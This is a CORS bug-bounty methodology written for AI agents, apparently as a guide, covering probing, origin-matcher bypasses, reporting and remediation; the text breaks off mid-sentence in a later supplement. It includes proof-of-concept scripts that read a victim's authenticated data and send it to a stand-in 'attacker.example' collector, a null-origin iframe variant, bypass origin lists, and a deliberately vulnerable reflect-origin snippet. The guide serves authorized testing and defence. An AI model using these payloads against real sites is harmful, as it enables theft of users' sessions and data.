---
class: cors
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
last-refresh: "2026-12-16"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: Glances simple-request wildcard read, Litestar unescaped-dot instance, JSONP read channel, OAuth authorization-code theft chain, Corser — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only; supplement 2 2026-12-16: PNA→LNA supersession, matcher-table rows (extension origins, redirect-taint null, IDN/punycode, scheme/port, path-matcher axis), preflight-side envelope, framework guards + evasions, 7 mechanism-verified precedent rows, S3/GCS shapes, CorsMe/CORStest — merged from three dispatched deep-research reports (claude-opus-4-8), every claim primary-source-verified, additions-only"
provenance: "upstream facts: WHATWG Fetch Standard (CORS protocol §3.2–3.3; Access-Control-Allow-Credentials case-sensitivity §3.3.4; credentials-mode table §3.3.5; accessed 2026-12-02), MDN Web Docs CORS guide (simple-request conditions, preflight headers, Vary: Origin, credentials/wildcard rules, SameSite note; accessed 2026-12-02), PortSwigger Web Security Academy (CORS misconfiguration classes: origin reflection, null trust, prefix/suffix matching, subdomain trust, TLS downgrade, intranet proxy; accessed 2026-12-02), WICG Private Network Access draft + Chrome developers PNA preflight documentation (Access-Control-Request/Allow-Private-Network, secure-context rule, targetAddressSpace; accessed 2026-12-02); corpus: 9 writeup files (marker-gated; internal coverage ledger); supplement 1 2026-12-15: aw-junaid/bug-bounty (methodology + CORS cheatsheet; MIT; accessed 2026-12-15), diff-first, additions-only — CVE-2026-33533 and its follow-up CVE-2026-46608 (Glances) against GitHub advisories GHSA-7p93-6934-f4q7/GHSA-87qc-fj39-wccr, CVE-2026-25478 (Litestar 2.19.0, fixed 2.20.0) against GHSA-2p2x-hpg8-cqp2, Corser against the cyinnove repo; supplement 2 2026-12-16: three dispatched deep-research reports (claude-opus-4-8; primary-source law, unverified leads refused) — WICG LNA explainer + Chrome blog/142 release notes (PNA preflight superseded by the Local Network Access permission prompt), WHATWG Fetch + MDN COEP/fetch-metadata/SameSite (ORB/COOP/COEP non-mitigation, Fetch-Metadata coexistence, third-party-cookie reversal), Chromium extension-CORS and idn docs, MDN Max-Age/Expose-Headers, RustSec RUSTSEC-2024-0421 (idna CVE-2024-12224), AWS/GCS bucket-CORS docs, Spring javadoc, MS Learn ASP.NET CORS, nginx headers module, kube-apiserver reference, GHSA records for the 7 precedent rows (Strapi/memos/PILOS/fiber/casdoor/flask-cors x2), CorsMe/CORStest repos — all accessed 2026-12-16"
---

# Cross-Origin Resource Sharing (CORS) Methodology

Companion overview: [[cors]]. Tools are named in prose; the tools vault
owns their reference pages. Ecosystem-specific pivots (OAuth and token
endpoints, GraphQL transports, WebSocket protocol handshakes,
cloud object-storage bucket CORS) live in the corresponding units of the
technology vault — this methodology owns the class-generic path to them.

The whole method is a few crafted requests plus a browser proof-of-concept
you host yourself: single-request, low-volume probing on the authorized
surface; no high-volume origin fuzzing beyond what the customer agreed to.
Prove disclosure with **two accounts you own** — the attacker page reads
*your own* second account — never another user's data. Host the PoC on an
origin you control and exfiltrate only to a collector you control.
State-changing cross-origin actions are gated behind separate agreement;
reading is the default.

## 1. The CORS model in one page

The caller is an attacker page running in a victim's browser; a
server-side CORS policy decides cross-origin read access from the
attacker-chosen `Origin` header. An outbound sharing header is not a
vulnerability. The finding is the trust-policy failure — the server
admits an origin whose holder should not read the resource — and
*disclosure* is a separate claim from *reach*. Work the chain in order:
find the CORS endpoints, confirm the origin decision, establish what a
credentialed read discloses, defeat the matcher, report reach-then-
disclosure.

### Where the money is (triage priority)

| Priority | Target | Why it pays |
|---|---|---|
| 1 | Reflected `Origin` + `ACAC: true` on an authenticated JSON API | any origin reads the victim's authenticated data — tokens, PII, CSRF tokens |
| 2 | Allowlist match flaw (suffix/prefix/regex) + `ACAC: true` | same once you find a passing attacker origin |
| 3 | Trusted `null` + `ACAC: true` | forge `Origin: null` from a sandboxed iframe; read authenticated data |
| 4 | Subdomain-wide trust + XSS or takeover on a subdomain | chain through the subdomain to a credentialed read of the parent |
| 5 | `ACAO: *` on an intranet / private-network resource | victim's browser as a read proxy into the internal network (no creds) |
| 6 | Reflected `Origin`, no credentials, public data | config smell; impact only via cache poisoning or chaining |

### Triage intake — four answers that set the plan

Answer these before Phase 0; they decide which phases matter:

1. **Is the response authenticated / per-victim?** If an unauthenticated
   `curl` returns the same bytes, a cross-origin read discloses nothing
   new — pivot to the network-position or cache branch instead of the
   credentialed read.
2. **Do the victim's credentials actually ride the request?** `ACAC:
   true` is necessary but not sufficient: the session must travel
   cross-site. A `SameSite=Lax`/`Strict` cookie (Lax is the modern
   browser default) is not sent on a cross-site fetch, and an
   `Authorization: Bearer` token the site's own JS sets cannot be
   attached by the attacker page at all. The credentialed-read branch is
   live mainly against `SameSite=None` cookie sessions or HTTP Basic/
   digest auth.
3. **What is the server's origin decision rule** — static `*`, reflect,
   allowlist (prefix/suffix/regex), or `null` trust? Decides Phase 3.
4. **What does the readable response contain** — session token, API key,
   CSRF token, PII? Sets the escalation and the severity ceiling.

### Scope discipline (applies to every phase)

- One crafted request per origin variant to read response headers; no
  high-volume origin fuzzing beyond the agreed surface.
- Demonstrate disclosure against your own second account; never pull
  another user's data to prove the point.
- Host the PoC on an origin you control; exfiltrate to a collector you
  control.
- If the CORS-shared endpoint also writes, treat the state-changing
  proof as separately gated — confirm the read first.

## Phase 0 — Find the CORS surface

### 0.1 The one-header probe

Every candidate endpoint gets one request carrying an attacker `Origin`
header, sent with the victim's session for the authenticated case. The
tell is in the response headers, not the body:

    GET /api/account HTTP/1.1
    Host: example.com
    Origin: https://attacker.example
    Cookie: <victim session>

Read the response for:

    Access-Control-Allow-Origin: https://attacker.example   <- reflected: strong signal
    Access-Control-Allow-Credentials: true                  <- the conjunction that matters

A reflected attacker origin plus `ACAC: true` is the headline signal.
Everything else in this phase is finding more endpoints to point this
probe at.

### 0.2 Where CORS endpoints hide — feature lexicon

Prefer the application's cross-origin call sites (what the SPA's
JavaScript fetches) over name-guessing, but flag these as reading cues:

    /api/*  /v1/*  /graphql  /me  /account  /profile  /session
    /settings  /export  /download  /user  /keys  /token  /csrf
    any endpoint returning JSON that a front-end on another origin reads

Feature families that end up CORS-shared: per-user JSON APIs, token and
API-key endpoints, CSRF-token issuers, data-export/download endpoints,
GraphQL gateways, WebSocket/EventSource handshakes, and any
microservice behind a shared CORS gateway.

### 0.3 What to enumerate

- Every authenticated JSON endpoint, each probed with a crafted
  `Origin`.
- Endpoints that return tokens, keys, or CSRF tokens (highest value).
- Internal hostnames and intranet apps reachable from employee browsers
  (the network-position branch, 2.4).
- WebSocket/EventSource handshakes that reuse the HTTP origin allowlist.
- Product fingerprint for a known CORS-default advisory before testing
  generically.

### 0.4 First 15 minutes checklist

- Inventory cross-origin call sites and authenticated JSON endpoints.
- Drop the one-header probe (0.1) into each candidate in one pass.
- Note which endpoints return secrets (tokens/keys/CSRF tokens).
- Record the session mechanism (cookie + `SameSite` value, or
  header-token auth) — it decides whether the credentialed read is live.
- Fingerprint the product for a known CORS-default CVE.

## Phase 1 — Confirm the origin decision

### 1.1 The probe set

Send the same request with a spread of `Origin` values and diff the
ACAO/ACAC response headers. One request each — this is not fuzzing:

    Origin: https://attacker.example              (arbitrary, unrelated)
    Origin: https://example.com.attacker.example  (prefix / unanchored-regex probe)
    Origin: https://attackerexample.com           (suffix probe — register if it passes)
    Origin: https://sub.example.com               (subdomain trust probe)
    Origin: null                                   (null-trust probe)
    (no Origin header)                             (baseline)

### 1.2 Decision table — what each response state establishes

| Response to the crafted `Origin` | Establishes (reach) | Does NOT establish (disclosure) |
|---|---|---|
| `ACAO: <your attacker origin>` + `ACAC: true` | an arbitrary origin is admitted to a credentialed read | that the body holds anything victim-specific, or that credentials actually ride the request — confirm both |
| `ACAO: <attacker origin>`, no `ACAC` | the origin is admitted, but no credentials are exposed | any authenticated disclosure — the attacker's own server could fetch the same bytes |
| `ACAO: null` + `ACAC: true` (only when you sent `null`) | `null` is trusted; forgeable from a sandboxed iframe | disclosure until the iframe PoC actually reads victim content |
| `ACAO: *` | wildcard; the browser permits no credentialed read | authenticated disclosure — pivot to the intranet-position or cache branch |
| `ACAO` echoes only *allowed* origins, not yours | a real allowlist is in force | a bypass — proceed to Phase 3 matcher tests |
| no ACAO at all | the endpoint is not CORS-shared | nothing — not this class on this endpoint |

Discipline: a reflected origin is **reach**, confirmed by headers.
**Disclosure** is a separate claim, confirmed only by reading
victim-varying content in a browser PoC with credentials that actually
travel. Record them separately; a header reflection over a public body
is not yet a finding.

### 1.3 The honest credentialed-vs-not discount

Pre-empt two over-claims before they reach a report:

- **"It reflects my origin, so it's critical."** Only if a credentialed
  read of that endpoint returns something the attacker could not get
  unauthenticated. Reflection without `ACAC: true`, or over a public
  body, or where the session cookie is `SameSite=Lax`/`Strict` so it
  never rides the cross-site fetch, discloses nothing new. Confirm the
  read, don't infer it from the header.
- **"No credentials, so it's harmless."** Two exceptions keep a
  non-credentialed reflection live: the response varies by the victim's
  *network position* (an intranet resource — 2.4), or a shared cache
  replays the reflected ACAO to other origins (2.5). Name which
  exception applies, or downgrade to a configuration note.

## Phase 2 — Map the capability (what the read buys)

### 2.1 The credentialed read PoC

Host this on an origin you control; open it as a logged-in victim (your
own second account). It performs the cross-origin credentialed read and
ships the body to your collector:

```html
<!-- served from https://attacker.example, opened by a logged-in victim -->
<script>
fetch('https://example.com/api/account', { credentials: 'include' })
  .then(r => r.text())
  .then(d => fetch('https://attacker.example/collect',
                   { method: 'POST', body: d }));
</script>
```

`credentials: 'include'` (XHR: `withCredentials = true`) sends the
victim's cookies, HTTP auth, and TLS client certs — **not** a custom
`Authorization` header the real app sets in its own JavaScript, which the
attacker page has no way to supply. So the read returns authenticated
content only when the session itself rides the cross-site request:
cookie sessions marked `SameSite=None`, or HTTP Basic/digest auth. A
`SameSite=Lax`/`Strict` cookie (Lax being the current default) produces
the unauthenticated view no matter how permissive the CORS headers are —
record that as the precondition, and verify it rather than assuming it.

### 2.2 The null-origin PoC (sandboxed iframe)

When the allowlist trusts `null`, a sandboxed iframe without
`allow-same-origin` has an opaque origin and emits `Origin: null`:

```html
<!-- emits Origin: null -->
<iframe sandbox="allow-scripts" srcdoc='
  <script>
    fetch("https://example.com/api/account", { credentials: "include" })
      .then(r => r.text())
      .then(d => fetch("https://attacker.example/collect",
                       { method: "POST", body: d }));
  </script>'></iframe>
```

A `data:text/html,...` document loaded in a sandboxed iframe is the other
documented `null` source; browsers also emit `null` on cross-origin
redirects and from `file:` documents. The credential prerequisite from
2.1 still applies.

### 2.3 What the disclosed content buys (each a separate consequence)

- **Session token / bearer token** → session or account takeover.
- **API key** → authenticated API access as the victim.
- **CSRF token** → defeats the site's CSRF protection; chain to a
  state-changing request (the CSRF class owns the follow-through — read
  the token here, forge the action there).
- **PII / account data** → a confidentiality finding on its own.

Evidence each consequence separately; reaching an endpoint that *could*
return a token is not reading one.

### 2.4 The intranet / network-position branch (no credentials needed)

When an internal host reachable from the victim's browser returns
`ACAO: *` (or reflects), an external page can use the victim's browser as
a read proxy into the private network — the victim's network position,
not their credentials, is the asset. The archetype is an internal reader
or dashboard that will fetch and return arbitrary internal URLs.

Modern browsers gate this with Private Network Access (the CORS-RFC1918
successor proposal; still evolving and not uniformly enforced): a request
from a public page to a private or loopback address triggers a special
preflight that must be answered with `Access-Control-Allow-Private-
Network: true` (the request carries `Access-Control-Request-Private-
Network: true`), and the initiating context must be secure. PNA narrows
this branch but does not erase it — enforcement varies by browser and
version, and the `targetAddressSpace` fetch option plus per-device
permission prompts exist for legitimate private requests. Test it, and
state the browser/version precondition in the report. Onward pivots once
you can reach an internal service belong to the technology vault's
relevant units.

### 2.5 The cache-poisoning branch

A server that reflects `Origin` without `Vary: Origin` behind a shared
cache can have the ACAO computed for one origin stored and replayed to
another. That turns a per-request reflection into a cross-origin exposure
for every user served the cached response. Confirm the cache actually
keys on something other than `Origin` before claiming it, and keep the
probing low-volume — a poisoned shared cache affects real users.

## Phase 3 — Defeat the origin matcher (bypass classes)

### 3.1 The matcher bypass table

Each row is a server matching mistake and the attacker origin that slips
through the gap between the server's string check and the browser's
exact-origin comparison:

| Server matching logic | Attacker origin that passes | Parser disagreement |
|---|---|---|
| reflects any `Origin` | `https://attacker.example` | no validation at all |
| `endswith("example.com")` | `https://attackerexample.com` (register it) | no boundary before the suffix |
| `endswith(".example.com")` / trusts all subdomains | any subdomain you can XSS or take over | trust delegated to every subdomain |
| `startswith("https://example.com")` | `https://example.com.attacker.example` | no boundary after the prefix |
| `contains("example.com")` | `https://example.com.attacker.example` | substring matches anywhere in the origin |
| unanchored regex `example\.com` | `https://example.com.attacker.example` | missing `^…$` anchors |
| regex with unescaped dot `example.com` | an origin where `.` matches any char, on a domain you can register | `.` is any-char metacharacter |
| trusts `null` | `Origin: null` via sandboxed iframe (2.2) | `null` treated as an admissible origin |
| trusts an `http://` sibling | a page from that HTTP origin via TLS-downgrade MITM (3.2) | scheme not pinned |

Combine freely: the server matcher and the browser's exact-origin gate
only have to disagree once. Where the allowlist trusts a host you can
then control — an open redirect on it, a dangling subdomain, an XSS —
that dependency becomes the key.

### 3.2 TLS downgrade via a trusted HTTP origin

If an HTTPS target allow-lists an `http://` subdomain (e.g.
`http://sub.example.com`), a network attacker who can intercept plain
HTTP wins even against a site that is HTTPS-everywhere with secure
cookies: force the victim's browser to make any plain-HTTP request,
inject a redirect to the trusted HTTP origin, serve a page from it that
issues the credentialed CORS read against the HTTPS target, and read the
response. The prerequisite is a network position (MITM of cleartext
HTTP) — state it explicitly; it is a stronger precondition than the
pure-web cases.

### 3.3 Subdomain pivots

When the allowlist trusts `*.example.com`, the CORS bug is only as strong
as the weakest subdomain. Find an XSS on any trusted subdomain, or a
dangling/takeover-able one, and serve the credentialed read from there.
The XSS and the subdomain takeover are separate findings in their own
classes; CORS is what turns either of them into a credentialed read of
the parent origin's data. Report the chain, and the subdomain weakness,
on their own evidence.

## Phase 4 — Report

### 4.1 Impact framing — reach, then disclosure

State the finding as a chain, not a severity row: **victim prerequisites
→ violated boundary → affected resource → demonstrated disclosure →
unverified dependencies.** Keep reach (the header reflection or matched
origin) and disclosure (content actually read with credentials that
travelled) as separate, separately-evidenced steps. "The server reflects
`Origin`" is reach; "an arbitrary origin reads the victim's session token
and API key" is the finding.

Illustrative chains (format, not a scoring table):

- logged-in victim visits attacker page → reflected `Origin` +
  `ACAC: true` on `/api/account`, session cookie `SameSite=None` →
  victim's bearer token read cross-origin → account takeover.
- same endpoint, but a non-credentialed reflection over public catalog
  data → configuration smell; material only via cache poisoning (2.5) or
  a further chain.
- external page + employee browser → `ACAO: *` on an internal dashboard
  reachable from that browser → internal data read via the victim's
  network position → impact scales with the internal resource and the
  browser's PNA enforcement.

Two triage discounts deserve pre-emption in the report text. **"It's
only reflected"** — answer by tying the reflection to the specific
credentialed content a browser PoC actually read, not by re-asserting the
header. **"The victim has to visit a page"** — that is the ordinary
client-side precondition this class shares with XSS and CSRF, not a
reason to discount; state the victim interaction plainly and let it stand.
If the program requests CVSS, record both score and vector, and
distinguish the confidentiality impact of the read from any follow-on
impact of what was read.

### 4.2 Evidence to capture

- The request carrying the crafted `Origin` and the full response
  headers showing ACAO reflecting it (or the bypass origin that matched)
  plus `ACAC: true`.
- A minimal PoC page hosted on an origin you control that performs the
  credentialed read and exfiltrates to a collector you control — run
  against your own second account, with the disclosed data redacted.
- The exact class of data disclosed (token / key / CSRF token / PII) and
  the session mechanism that let credentials ride (cookie `SameSite`
  value, or Basic auth).
- For null, subdomain, or matcher bypasses: the exact `Origin` value that
  passed and the server's response to it.
- For the intranet branch: the internal host, the response read, the
  network precondition, and the browser/version PNA behavior observed.

### 4.3 Remediation (report-grade)

- Maintain a server-side **allowlist of exact origins** — full
  scheme+host+port string equality — never a substring, prefix, suffix,
  or hand-rolled regex match.
- Echo `Access-Control-Allow-Origin` only for an allow-listed origin, and
  always send `Vary: Origin` so caches key on it.
- Never reflect arbitrary origins; never allow-list `null`; never pair
  `ACAO: *` with credentials (the browser blocks it anyway, and the
  reflect-origin workaround that evades the block is the bug).
- Scope `Access-Control-Allow-Credentials: true` to the few endpoints
  that genuinely need cross-origin credentialed reads; keep sensitive
  data same-origin, and prefer `SameSite=Lax`/`Strict` session cookies as
  independent defense in depth.
- CORS is browser-side only: keep server-side authentication,
  authorization, and CSRF defenses independent — a correct CORS policy is
  not a CSRF control and does not stop a forged request from arriving.

### 4.4 Code pairs

```js
// VULNERABLE — reflects any Origin and enables credentialed reads
app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', req.headers.origin); // attacker-chosen
  res.header('Access-Control-Allow-Credentials', 'true');
  next();
});
```

```js
// SECURE — exact-match allowlist, Vary: Origin, credentials only where needed
const ALLOWED = new Set(['https://app.example.com']);

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (ALLOWED.has(origin)) {                 // whole-string equality, no substring
    res.header('Access-Control-Allow-Origin', origin);
    res.header('Access-Control-Allow-Credentials', 'true');
  }
  res.header('Vary', 'Origin');              // caches must key on Origin
  next();
});
```

The secure version never sends `*` with credentials, never trusts
`null`, compares the entire origin string, and advertises `Vary: Origin`.
It is still not a CSRF defense — the state-changing endpoints behind it
need their own token or same-site checks.

## Appendix — tool mapping (tools vault owns the pages)

- **Burp Suite (Repeater)** — craft the single `Origin`-varied request
  and read the ACAO/ACAC response headers; Burp's scanner flags
  reflected-origin and permissive CORS. The default instrument for
  Phase 1.
- **Corsy / CORScanner** — automate origin-reflection and matcher-flaw
  probing across many endpoints; keep it scoped and low-volume.
- **A browser you control + a simple collector** (netcat or
  `python3 -m http.server` on `ATTACKER_IP`) — host and run the
  credentialed-read PoC and capture the exfiltrated body.
- **Burp Collaborator / a controlled host** — the exfil endpoint for the
  PoC when you want an off-box, logged receiver.

## References

- WHATWG Fetch Standard — CORS protocol (§3.2 `Origin`/`null` grammar,
  §3.3 CORS response headers, §3.3.4 `Access-Control-Allow-Credentials`
  case-sensitive `true`, §3.3.5 credentials-mode sharing table) —
  fetch.spec.whatwg.org, accessed 2026-12-02.
- MDN Web Docs — Cross-Origin Resource Sharing (CORS) guide
  (simple-request conditions and safelisted headers, preflight mechanism,
  `Vary: Origin`, wildcard-with-credentials rules, `Access-Control-
  Expose-Headers`, `SameSite`/third-party-cookie note) —
  developer.mozilla.org, accessed 2026-12-02.
- PortSwigger Web Security Academy — CORS and Access-Control-Allow-Origin
  (origin reflection, whitelisted `null`, prefix/suffix/regex matching
  errors, subdomain-trust XSS chain, TLS downgrade via HTTP origin,
  intranet `*` proxy, prevention guidance) — portswigger.net, accessed
  2026-12-02.
- WICG Private Network Access draft and Chrome developers PNA preflight
  documentation (`Access-Control-Request-Private-Network` /
  `Access-Control-Allow-Private-Network`, secure-context requirement,
  `targetAddressSpace`, CORS-RFC1918 lineage) — wicg.github.io /
  developer.chrome.com, accessed 2026-12-02.

## Supplement (2026-12-15) — aw-junaid reference sweep

Source: aw-junaid/bug-bounty (methodology + CORS cheatsheet; MIT;
accessed 2026-12-15); additions verified against primary advisories.
Diff verdict: the pair maps almost entirely onto Phases 0–3 — origin
reflection, null-trust via sandboxed iframe, the matcher-flaw table,
subdomain XSS chaining, TLS downgrade, the withCredentials PoC shape,
and the allowlist remediation. Deltas that survived verification:

- **Simple-request reads of unauthenticated internal APIs (2.4
  extension).** A wildcard on a service that needs no credentials is
  still a full cross-origin read, because `text/plain` is a
  CORS-safelisted content type: the POST fires with no preflight and
  the body is readable — no ACAC required when the body itself is the
  payload. Instance: Glances in XML-RPC server mode (`glances -s`)
  answered every response with `Access-Control-Allow-Origin: *` and
  parsed the XML-RPC body regardless of `Content-Type`, so any web
  page could POST an XML-RPC call as `text/plain` and read the full
  monitoring dataset — hostname, interfaces, process list with
  command lines (CVE-2026-33533, fixed 4.5.3). Trap note: the 4.5.3
  mitigation itself collapsed any multi-origin `cors_origins`
  allowlist back to the wildcard until 4.5.5 (CVE-2026-46608) —
  verify the emitted ACAO, not the operator's configuration intent.
- **Unescaped-dot regex instance (3.1 row, named home).**
  Framework-built allowlists compiled into a regex without escaping:
  Litestar 2.19.0 (CVE-2026-25478, fixed 2.20.0) matched
  `https://goodXexample` against an allowlist of
  `https://good.example` via fullmatch on the unescaped `.` — the
  registerable any-char domain from the 3.1 table, in framework
  defaults rather than hand-rolled matching code.
- **JSONP as the pre-CORS read channel (Phase 0 note).** An endpoint
  returning JSON that also honors a callback parameter wraps the body
  in executable script: the `<script>`-tag read path is outside CORS
  entirely, and the script fetch carries the victim's cookies with
  it. Probe `?callback=` (and `jsonp`/`cb` variants) on every JSON
  endpoint that fails the header probe — a callback-shaped response
  is its own finding, not a CORS one, but it discloses the same
  authenticated body.
- **OAuth authorization-code theft via the credentialed read (2.3
  extension).** Where an authorization endpoint returns the code in
  JSON when asked, `Accept: application/json` is a safelisted header
  — the credentialed GET needs no preflight — so a reflected-origin
  CORS bug becomes code interception: the attacker page reads the
  code out of the JSON-mode authorize response, then posts the
  exchange as urlencoded (also preflight-free; readable too where the
  same permissive policy admits the token endpoint). This class owns
  the read that hands over the code; the OAuth unit owns the flow
  semantics.
- **Corser (appendix addition).** Go CORS misconfiguration scanner
  alongside Corsy/CORScanner, with a proxy mode that Burp feeds as an
  upstream and per-finding PoC generation. Same low-volume scoping as
  the other scanners.

## Supplement 2 (2026-12-16) — the browser layer moved, the matcher's missing rows, verified precedent

*Source: three dispatched deep-research reports (model claude-opus-4-8,
total research spend $5.37), each held to the primary-source law with
per-claim verification markers; research diffed against this playbook
before writing. Everything below is verified against a primary source
(WHATWG/WICG specs, Chrome developer docs, MDN, framework vendor docs,
RustSec/GHSA advisory records). Refused at the merge: the Chrome-145
LNA permission-split milestone (lead-grade), Shopizer CVE-2025-51605
and Eramba CVE-2025-55462 (advisory bodies would not render), and
CVE-2020-1741's mechanism (same). Extends 2.4, 1.3, 3.1, Phase 2/3,
and 4.3; corrects one stale mechanism (the PNA preflight) by
supersession note, per the additions-only contract.*

### 2.1 The browser layer moved (extends 2.4 and 1.3)

- **PNA's preflight is superseded by Local Network Access (LNA).**
  2.4's mechanism — the `Access-Control-Request/Allow-Private-Network`
  preflight — is no longer Chrome's gate: PNA was put on hold and
  replaced by **LNA**, which "gating access on a permission rather than
  via preflight requests" — "there are no preflights" (WICG explainer).
  Stable in Chrome 142 (released 2026-10-28). The address-space model
  gates public→local, public→loopback, and local→loopback across
  fetch/subresource loads, subframe navigations, service-worker
  fetches, WebSocket, and WebRTC; top-level navigations are not gated.
  Operator shift: the gate is now a **victim permission click**, not a
  server-emitted header — the internal host no longer answers a
  preflight you can inspect or reason about, and the evidence to
  capture becomes whether the LNA prompt appeared and was granted, per
  Chrome version. The secure-context requirement carries over (an
  `http://` or sandboxed launcher cannot request it), and the
  capability is delegated to subframes via the
  `local-network-access` Permissions-Policy feature. Non-Chromium
  browsers have no equivalent gate — 2.4's "enforcement varies by
  browser" hedge still governs there.
- **ORB/CORP/COOP/COEP do not gate this class.** A cors-mode read
  granted by ACAO+ACAC is handed to JavaScript by the CORS machinery
  itself; ORB/CORB only inspect **no-cors/opaque** responses (the
  bytes the attacker page already cannot read), and COEP's CORP check
  bites only on no-cors embeds ("requests made in cors mode won't be
  blocked by COEP … but must still be permitted by CORS" — MDN). Do
  not treat any of these headers as a mitigation of a reflected-origin
  credentialed read — name that in the report when a triager raises
  them.
- **Fetch Metadata coexists with the bug.** A Resource Isolation
  Policy on `Sec-Fetch-Site`/`Mode`/`Dest` rejects cross-site requests
  before processing, and the `Sec-` prefix makes the headers
  unforgeable from page JavaScript — but endpoints "intended for
  cross-site contexts (e.g., CORS)" must be explicitly exempted for
  the feature to function, so the exempted CORS endpoint is precisely
  where the misconfiguration lives. A read that should work and
  doesn't: name Fetch Metadata as the reason; a working read: the
  defense was scoped around the path.
- **The credentialed-read branch is now Chrome-centric.** Google
  reversed the universal third-party-cookie phase-out (April 2025), so
  `SameSite=None; Secure` cookies still ride cross-site in Chrome by
  default and the 1.3/2.1 precondition holds there. Safari (ITP) and
  Firefox (ETP/Total Cookie Protection) block third-party cookies by
  default — against those browsers the credentialed cross-site read is
  dead regardless of `SameSite`. State the browser when claiming the
  credentialed branch.

### 2.2 The matcher table's missing rows (extends 3.1)

- **Extension-scheme origins.** Only extension background/service-worker
  contexts emit `Origin: chrome-extension://<id>` /
  `moz-extension://<uuid>` (content-script fetches have carried the
  *host page's* origin since Chrome 85, with an automatic background
  retry). A backend that keeps a browser extension working by
  reflecting any `chrome-extension://` origin with `ACAC: true` is the
  arbitrary-reflection bug in a scheme costume. The Firefox tell:
  `moz-extension` origins embed a per-install random UUID, so *no
  exact allowlist of one is possible* — any rule accepting a
  `moz-extension` origin is by construction a prefix/substring match
  worth probing.
- **Redirect-taint is the null mechanism — one hop is enough.** The
  Fetch Standard serializes a request's origin as `null` once a
  redirect in the chain crosses origins, and the flag **persists for
  the rest of the chain even if the final hop lands back same-origin**
  (A → B → A emits `Origin: null`). An allowlist trusting `null` is
  therefore reachable from any flow routable through a single
  cross-origin hop — an open redirect on the target itself is a clean
  trigger, which chains this class to open-redirect findings.
- **IDN/punycode normalization mismatch.** A matcher that runs one
  side through a buggy IDNA implementation can equate two different
  hosts: Rust `idna` ≤ 0.5.0 accepted punycode labels that decode to
  nothing non-ASCII (CVE-2024-12224 / RUSTSEC-2024-0421, fixed in
  `idna` 1.0.0+ / `url` 2.5.4+, root cause UTS 46 pre-rev-33), so
  `xn--`-masked variants of a trusted name compared equal after
  processing. Probe allowlisted hosts with their Unicode, `xn--`, and
  masked-that-decodes-back forms. Related browser note: Chromium's
  punycode/lookalike display defense is scheme-gated to `http`/`https`
  — the browser will not backstop a confusable riding `ws://` or a
  custom scheme.
- **The origin is scheme+host+port; matchers drop the tuple's
  halves.** A check comparing only the host admits
  `http://trusted.example` and `https://trusted.example:1337` — and
  the localhost family is the live instance:
  `http://localhost:3000`-style dev allowlists that trust `localhost`
  without the port open every local port a malicious page can bind
  (the DNS-rebinding adjacency). WebSocket handshakes carry an
  `Origin` header but are **not** CORS-governed: the WS endpoint's
  origin allowlist is entirely hand-rolled, so a matcher reusing the
  HTTP allowlist or treating `wss://` as `https://` is a distinct
  bypass surface — probe it separately.
- **The resource-matcher axis (paths, not origins).** Per-path CORS
  policy selection is a second matcher the 3.1 table (all origin-side)
  does not model. flask-cors ≤ 5.0.0 (fixed 6.0.0) carried both
  documented bugs: CVE-2024-6839 — the matcher "prioritizes longer
  regex patterns over more specific ones," so the *less-restrictive*
  rule wins on a sensitive path (CWE-41); CVE-2024-6866 — path
  matching is case-insensitive (the host-matching `try_match` reused
  for paths), so `/API/SECRET` draws the rule meant for `/public`
  (CWE-178). When an app sets different CORS policies per path, probe
  path casing and overlapping partial-path variants.

### 2.3 The preflight-side envelope (extends Phases 2–3)

- **`Access-Control-Max-Age`: caps and the stale-permission window —
  not poisoning.** The CORS-preflight cache is keyed per (network
  partition, serialized origin, URL, credentials, method, header
  name), so one origin cannot poison another's entry —
  "preflight-cache poisoning" is not a thing in a conformant browser.
  The real quirk: caps (5 s default when absent; 2 h Chromium since
  v76; 24 h Firefox) mean a cached `Allow-Methods`/`Allow-Headers`
  grant outlives a server-side tightening until expiry — a wide
  `Max-Age` widens the exploitation window of a confirmed bypass.
- **`Allow-Headers`/`Allow-Methods` reflection is the preflight-side
  twin of Origin reflection.** A server echoing
  `Access-Control-Request-Headers` into `Allow-Headers` (or the
  request method into `Allow-Methods`) without an allowlist lets the
  attacker page add otherwise-blocked headers/methods to the
  credentialed request — combine with an origin bypass for the full
  primitive. Two over-claims to kill: an `OPTIONS` preflight never
  carries credentials and never executes the handler, so "auth bypass
  via OPTIONS" is a middleware-*ordering* story (auth before CORS
  401s legitimate preflights; CORS before authz reveals endpoint
  existence), not an authorization bypass; and
  `Allow-Headers: Authorization` only permits a *script-supplied*
  `Authorization` value — the attacker page still cannot read or set
  the victim's app-issued token, so it is a smell, not the
  credentialed-read primitive.
- **`Access-Control-Expose-Headers` is a response-header leak
  channel.** Cross-origin scripts read only the safelisted response
  headers by default; anything else — a CSRF token echoed in a
  header, `X-Subject-Token`, internal correlation/debug headers — is
  readable *because the server named it* in `Expose-Headers`. Edge
  rules: `*` in `Expose-Headers` works only for non-credentialed
  responses (on `ACAC: true` it is the literal name `*` and matches
  nothing), and `Authorization` must always be listed explicitly. Once
  an origin bypass + traveling credentials are established, enumerate
  what `Expose-Headers` reveals.

### 2.4 Framework guards and their evasions (extends 4.3)

Spring (`IllegalArgumentException` on `allowCredentials`+`allowedOrigins
"*"`), ASP.NET Core (invalid CORS response on `AllowAnyOrigin`+
`AllowCredentials`), and gofiber/fiber (startup panic, the
CVE-2024-25124 fix) all **refuse** the literal `*`+credentials pair.
Finding it in the wild therefore means an operator defeated a guard —
and the guard's blind spot is the same everywhere: **reflecting the
caller's Origin** puts a concrete value in ACAO and passes all three.
The named idioms:

- **Spring `allowedOriginPatterns`** — the sanctioned
  credential-compatible alternative echoes *the matched origin* (not
  `*`) with `ACAC: true`, so a broad pattern
  (`https://*.domain1.com`, `[*]` port lists, unpinned scheme) is a
  credentialed reflection that passed the framework's own validation.
  Probe Spring targets for pattern breadth, not just the literal `*`.
- **ASP.NET Core `SetIsOriginAllowed(_ => true)`** with
  `AllowCredentials` — Microsoft's own doc names this as the insecure
  bypass idiom; it is .NET's reflection form. Also: `UseCors` must sit
  between `UseRouting` and `UseEndpoints`/`UseAuthorization` — a
  misordered pipeline drops CORS headers on some responses, so
  "intermittent/absent ACAO" in triage means re-test, not "unshared."
- **nginx `add_header`** — the hand-rolled reflection is
